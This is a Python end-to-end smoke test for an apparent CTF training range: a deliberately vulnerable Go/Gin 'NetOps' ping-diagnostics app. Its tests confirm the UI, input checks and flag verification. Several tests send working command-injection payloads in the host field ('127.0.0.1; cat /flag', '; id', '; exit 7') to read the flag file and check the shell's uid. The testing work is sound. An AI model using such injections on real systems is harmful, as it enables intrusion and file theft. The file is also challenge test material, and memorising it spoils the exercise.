#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 5（cmdi-go-gin）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查
  2. 首页为浅色「NetOps 网络巡检 / 连通性诊断」页面，不含题面、Hint、Flag 表单或 /verify 入口
  3. 健康检查与首页不直接泄露 flag
  4. 前端仅用 textContent 渲染诊断输出，不含 innerHTML 等 HTML 注入汇点
  5. 正常诊断 127.0.0.1 / localhost 真实可用（ICMP echo、退出码 0）
  6. 空主机、超长主机、畸形 JSON 的输入校验
  7. /verify 对错误、缺失、空值、非字符串 flag 返回 passed=false
  8. 真实命令注入 `127.0.0.1; cat /flag` 从诊断输出读取 flag
  9. /verify 接受注入得到的 flag
 10. 注入 `id` 证明诊断命令以非 root uid 10001 运行
 11. 注入 `exit 7` 验证退出码如实返回
 12. /flag、/flag.txt、/app/flag.txt 不能经由 HTTP 静态资源直接获取

用法：
  python scripts/smoke_test.py --base-url http://127.0.0.1:8080 \
      --expected-flag "flag{dev_cmdi_go_gin_2026}"

退出码：0 全部通过；1 存在失败项。
"""

from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.request
from typing import Any


def call(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 20.0,
) -> tuple[int, dict[str, str], str, str]:
    """返回 (status, headers, body_text, final_url)，4xx/5xx 不抛异常。"""
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=timeout) as resp:
            status = resp.status
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            body = resp.read().decode("utf-8", errors="replace")
            return status, resp_headers, body, resp.geturl()
    except urllib.error.HTTPError as err:
        resp_headers = {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        body = err.read().decode("utf-8", errors="replace") if err.fp else ""
        return err.code, resp_headers, body, err.geturl()


def json_post(
    opener: urllib.request.OpenerDirector,
    url: str,
    payload: dict[str, Any],
) -> tuple[int, dict[str, str], str, str]:
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    return call(
        opener,
        "POST",
        url,
        data=data,
        headers={"Content-Type": "application/json; charset=utf-8", "Accept": "application/json"},
    )


def parse_json(body: str) -> dict[str, Any]:
    try:
        value = json.loads(body)
    except (json.JSONDecodeError, TypeError):
        return {}
    return value if isinstance(value, dict) else {}


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="cmdi-go-gin end-to-end smoke test")
    parser.add_argument("--base-url", default="http://127.0.0.1:8080", help="靶场实例访问地址")
    parser.add_argument(
        "--expected-flag",
        default="",
        help="期望的 flag（调度器注入值）；不填则仅按 flag{...} 格式与 /verify 结果验证",
    )
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    expected = args.expected_flag
    c = Checker()
    opener = urllib.request.build_opener()

    print(f"=== cmdi-go-gin smoke test | base={base} ===")

    # 1. 健康检查
    status, _, health_body, _ = call(opener, "GET", f"{base}/healthz")
    health = parse_json(health_body)
    c.check(
        "healthz returns 200 UP",
        status == 200 and health.get("status") == "UP" and health.get("service") == "netops-diagnostics",
        f"HTTP {status} {health_body.strip()}",
    )

    # 2. 首页与界面约束
    status, _, home, _ = call(opener, "GET", f"{base}/")
    c.check(
        "home page renders the light NetOps connectivity diagnostics UI",
        status == 200
        and "连通性诊断" in home
        and "NetOps 网络巡检" in home
        and 'id="diagnoseForm"' in home
        and 'id="host"' in home,
        f"HTTP {status} bytes={len(home.encode('utf-8'))}",
    )
    c.check(
        "home page contains no challenge hints, verify endpoint or flag form",
        all(
            token not in home
            for token in ("命令注入", "漏洞", "题目", "Hint", "提示", "提交 Flag", "flag{", "/verify", "分值")
        ),
        "only brand, diagnostics form and result area are rendered",
    )
    c.check(
        "health and home do not directly leak the flag",
        "flag{" not in health_body
        and "flag{" not in home
        and (not expected or (expected not in health_body and expected not in home)),
        "no flag value in /healthz or /",
    )
    status, _, app_js, _ = call(opener, "GET", f"{base}/static/app.js")
    c.check(
        "front-end renders server data with textContent and has no HTML injection sink",
        status == 200
        and "textContent" in app_js
        and "innerHTML" not in app_js
        and "insertAdjacentHTML" not in app_js
        and "outerHTML" not in app_js
        and "document.write" not in app_js
        and "eval(" not in app_js,
        f"HTTP {status} bytes={len(app_js)}",
    )
    status, headers, _, _ = call(opener, "GET", f"{base}/static/style.css")
    c.check(
        "light-theme stylesheet is served with the expected content type",
        status == 200 and "text/css" in headers.get("content-type", ""),
        f"HTTP {status} Content-Type={headers.get('content-type', '')}",
    )

    # 3. 正常诊断
    status, _, body, _ = call(opener, "POST", f"{base}/api/diagnose", data=json.dumps({"host": "127.0.0.1"}).encode("utf-8"), headers={"Content-Type": "application/json"})
    normal = parse_json(body)
    normal_output = normal.get("output", "")
    c.check(
        "normal diagnosis of 127.0.0.1 sends real ICMP echo and exits 0",
        status == 200
        and normal.get("exitCode") == 0
        and "ttl=" in normal_output
        and "0% packet loss" in normal_output
        and isinstance(normal.get("durationMs"), int)
        and normal.get("durationMs", -1) >= 0
        and normal.get("timedOut") is False,
        f"HTTP {status} exitCode={normal.get('exitCode')} durationMs={normal.get('durationMs')}",
    )
    c.check(
        "normal diagnosis output does not contain the flag",
        (not expected) or (expected not in normal_output),
        "ICMP echo output only",
    )
    status, _, body, _ = call(opener, "POST", f"{base}/api/diagnose", data=json.dumps({"host": "localhost"}).encode("utf-8"), headers={"Content-Type": "application/json"})
    localhost = parse_json(body)
    c.check(
        "hostname diagnosis (localhost) also works",
        status == 200 and localhost.get("exitCode") == 0 and "ttl=" in localhost.get("output", ""),
        f"HTTP {status} exitCode={localhost.get('exitCode')}",
    )

    # 4. 输入校验
    for name, payload, expected_status in (
        ("empty host is rejected", {"host": "   "}, 400),
        ("oversized host is rejected", {"host": "a" * 513}, 400),
    ):
        status, _, body, _ = json_post(opener, f"{base}/api/diagnose", payload)
        parsed = parse_json(body)
        c.check(
            name,
            status == expected_status and isinstance(parsed.get("error"), str) and bool(parsed.get("error")),
            f"HTTP {status} error={parsed.get('error', '')}",
        )
    status, _, body, _ = call(
        opener,
        "POST",
        f"{base}/api/diagnose",
        data=b"{not-json",
        headers={"Content-Type": "application/json"},
    )
    c.check(
        "malformed diagnosis JSON is rejected with 400",
        status == 400 and bool(parse_json(body).get("error")),
        f"HTTP {status} {body.strip()}",
    )

    # 5. /verify 负例
    negative_cases = (
        ("/verify rejects wrong flag", {"flag": "flag{definitely_wrong}"}),
        ("/verify rejects missing flag field", {"not_flag": "x"}),
        ("/verify rejects empty flag", {"flag": ""}),
        ("/verify rejects non-string flag", {"flag": 12345}),
    )
    for name, payload in negative_cases:
        status, _, body, _ = json_post(opener, f"{base}/verify", payload)
        c.check(
            name,
            status == 200 and parse_json(body).get("passed") is False,
            f"HTTP {status} {body.strip()}",
        )

    # 6. 真实命令注入：读取 /flag
    inject_host = "127.0.0.1; cat /flag"
    status, _, body, _ = json_post(opener, f"{base}/api/diagnose", {"host": inject_host})
    injected = parse_json(body)
    injected_output = injected.get("output", "")
    match = re.search(r"flag\{[^{}\r\n]+\}", injected_output)
    extracted = match.group(0) if match else ""
    if expected and expected in injected_output:
        extracted = expected
    c.check(
        "command injection `127.0.0.1; cat /flag` returns exit 0 with the flag in stdout",
        status == 200
        and injected.get("exitCode") == 0
        and "ttl=" in injected_output
        and bool(extracted),
        f"HTTP {status} exitCode={injected.get('exitCode')} output_tail={injected_output.strip().splitlines()[-1] if injected_output.strip() else ''}",
    )
    if expected:
        c.check(
            "flag extracted via command injection equals the expected injected flag",
            extracted == expected,
            f"expected={expected} extracted={extracted}",
        )
    else:
        c.check(
            "flag extracted via command injection has the expected flag format",
            bool(re.fullmatch(r"flag\{[^{}\r\n]+\}", extracted)),
            f"extracted={extracted}",
        )

    # 7. /verify 正例
    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": extracted})
    c.check(
        "/verify accepts the flag extracted via command injection",
        status == 200 and parse_json(body).get("passed") is True and extracted != "",
        f"HTTP {status} {body.strip()} | extracted={extracted}",
    )

    # 8. 注入验证运行身份与退出码回显
    status, _, body, _ = json_post(opener, f"{base}/api/diagnose", {"host": "127.0.0.1; id"})
    id_result = parse_json(body)
    c.check(
        "injected `id` confirms the diagnostic shell runs as non-root uid 10001",
        status == 200
        and id_result.get("exitCode") == 0
        and "uid=10001(netops)" in id_result.get("output", ""),
        f"HTTP {status} exitCode={id_result.get('exitCode')} output_tail={id_result.get('output', '').strip().splitlines()[-1] if id_result.get('output', '').strip() else ''}",
    )
    status, _, body, _ = json_post(opener, f"{base}/api/diagnose", {"host": "127.0.0.1; exit 7"})
    exit_result = parse_json(body)
    c.check(
        "injected `exit 7` is reported as exitCode 7 in the diagnosis result",
        status == 200 and exit_result.get("exitCode") == 7,
        f"HTTP {status} exitCode={exit_result.get('exitCode')}",
    )

    # 9. Flag 文件不能通过 HTTP 静态资源直接获取
    static_checks = []
    for path in ("/flag", "/flag.txt", "/app/flag.txt"):
        status, _, body, _ = call(opener, "GET", f"{base}{path}")
        static_checks.append((path, status, "flag{" not in body))
    c.check(
        "flag files are not publicly served over HTTP",
        all(status == 404 and clean for _, status, clean in static_checks),
        ", ".join(f"{path}={status}" for path, status, _ in static_checks),
    )

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
